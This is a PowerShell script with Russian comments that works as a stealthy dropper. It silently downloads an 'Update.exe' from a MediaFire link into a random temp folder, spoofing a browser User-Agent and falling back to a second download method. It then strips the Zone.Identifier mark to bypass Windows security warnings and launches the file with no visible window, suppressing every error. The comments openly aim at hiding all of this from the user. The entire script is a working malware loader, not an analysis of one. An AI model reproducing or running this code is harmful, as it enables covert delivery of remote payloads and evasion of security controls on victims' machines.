# 1. Настройки окружения для полного молчания и отсутствия ошибок вывода
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue' # Отключает прогресс-бары, которые могут спамить консоль

# 2. URL и пути
$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 3. Создание временной папки
if (!(Test-Path $tempDir)) {
    New-Item -ItemType Directory -Path $tempDir -Force | Out-Null
}

# 4. Скачивание файла напрямую (быстрее и надежнее BITS для разовых задач)
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
} catch {
    # Fallback на Invoke-WebRequest если WebClient упал (редкость, но бывает на старых системах)
    try {
        Invoke-WebRequest -Uri $url -OutFile $destFile -UseBasicParsing -TimeoutSec 30
    } catch {
        exit # Если оба метода упали — тихо выходим, не показывая ошибку юзеру
    }
}

# 5. Проверка существования файла
if (Test-Path $destFile) {
    
    # 6. Ручное снятие метки зоны интернета (Zone.Identifier) через .NET
    # Это обходит проблемы с Unblock-File на некоторых политиках групповой политики
    try {
        $zoneId = Get-ItemProperty -Path $destFile -Stream Zone.Identifier -ErrorAction Stop
        Remove-ItemProperty -Path $destFile -Stream Zone.Identifier -ErrorAction SilentlyContinue
    } catch {
        # Если потока нет — значит файл уже чистый или система старая, продолжаем
    }

    # 7. Запуск процесса полностью скрытно
    # Используем CreateNoWindow=true вместо WindowStyle Hidden для более глубокого сокрытия
    $startInfo = New-Object System.Diagnostics.ProcessStartInfo
    $startInfo.FileName = $destFile
    $startInfo.CreateNoWindow = $true
    $startInfo.UseShellExecute = $false
    
    [System.Diagnostics.Process]::Start($startInfo) | Out-Null
}
